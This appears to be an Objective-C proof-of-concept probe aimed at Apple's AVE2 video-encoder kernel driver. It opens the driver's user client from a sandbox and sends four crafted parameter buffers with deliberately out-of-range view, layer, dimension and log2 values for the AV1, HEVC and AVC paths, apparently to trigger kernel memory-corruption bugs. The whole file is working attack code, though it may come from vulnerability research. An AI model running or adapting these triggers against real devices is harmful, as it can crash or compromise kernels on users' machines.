#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <stdlib.h>
#import <string.h>
#import "ProbeLog.h"
#import "Probes.h"

static io_connect_t gAVEConn = 0;
static io_service_t gAVESvc = 0;
static NSString *gAVEName = nil;

static BOOL OpenAVE(void) {
    if (gAVEConn) return YES;
    NSArray *names = @[ @"AppleAVE2Driver", @"AppleAVE2", @"AppleAVE2UserClient" ];
    for (NSString *name in names) {
        io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching(name.UTF8String));
        if (!svc) {
            [[ProbeLog shared] log:@"AVE: service %@ not found", name];
            continue;
        }
        for (uint32_t type = 0; type <= 4; type++) {
            io_connect_t conn = 0;
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), type, &conn);
            [[ProbeLog shared] log:@"AVE: %@ type=%u open kr=0x%x conn=0x%x",
                name, type, kr, conn];
            if (kr == KERN_SUCCESS && conn) {
                gAVEConn = conn;
                gAVESvc = svc;
                gAVEName = name;
                return YES;
            }
        }
        IOObjectRelease(svc);
    }
    return NO;
}

void ProbeAVE_Open(void) {
    if (OpenAVE()) {
        [[ProbeLog shared] log:@"AVE: opened via %@ conn=0x%x", gAVEName, gAVEConn];
    } else {
        [[ProbeLog shared] log:@"AVE: not openable from sandbox"];
    }
}

static void Set32(uint8_t *buf, size_t off, uint32_t v) {
    if (off + 4 <= 0x12C10) memcpy(buf + off, &v, 4);
}
static void Set16(uint8_t *buf, size_t off, uint16_t v) {
    if (off + 2 <= 0x12C10) memcpy(buf + off, &v, 2);
}

static void CallAVE(uint8_t *buf, const char *tag, uint32_t selector) {
    size_t outSize = 0;
    kern_return_t kr = IOConnectCallStructMethod(gAVEConn, selector, buf, 0x12C10, NULL, &outSize);
    [[ProbeLog shared] log:@"AVE param %s sel=%u -> kr=0x%x outSize=%zu",
        tag, selector, kr, outSize];
}

void ProbeAVE_Params(void) {
    if (!OpenAVE()) {
        [[ProbeLog shared] log:@"AVE params: skipped (not openable)"];
        return;
    }

    uint8_t *buf = calloc(1, 0x12C10);
    if (!buf) {
        [[ProbeLog shared] log:@"AVE params: calloc failed"];
        return;
    }

    // Case 1: AV1 + view/layer out of range (Mac-XK offsets)
    memset(buf, 0, 0x12C10);
    Set32(buf, 0x70, 3);        // codec_type = AV1
    Set32(buf, 0x7C, 0x40);     // view number
    Set32(buf, 0x80, 0x40);     // layer number
    Set32(buf, 0x510, 0x10000); // AV1 frame dimension
    Set32(buf, 0xE88, 0x1000);  // MCTF strength count
    CallAVE(buf, "av1-view64", 4);

    // Case 2: HEVC + oversized dimensions
    memset(buf, 0, 0x12C10);
    Set32(buf, 0x70, 2);        // HEVC
    Set32(buf, 0x7C, 0x40);
    Set32(buf, 0xCC8, 0x10000); // HEVC frame dimension (per Mac-XK)
    CallAVE(buf, "hevc-dim64k", 4);

    // Case 3: AVC + log2_max / dimension
    memset(buf, 0, 0x12C10);
    Set32(buf, 0x70, 1);        // AVC
    Set16(buf, 0x18AE, 0xFFF0); // AVC frame dimension
    Set16(buf, 0x18B6, 0xFFF0); // AVC log2_max
    CallAVE(buf, "avc-log2", 4);

    // Case 4: selector 5 variant with AV1 params
    memset(buf, 0, 0x12C10);
    Set32(buf, 0x70, 3);
    Set32(buf, 0x7C, 0x40);
    Set32(buf, 0x80, 0x40);
    CallAVE(buf, "av1-view64-sel5", 5);

    free(buf);
}
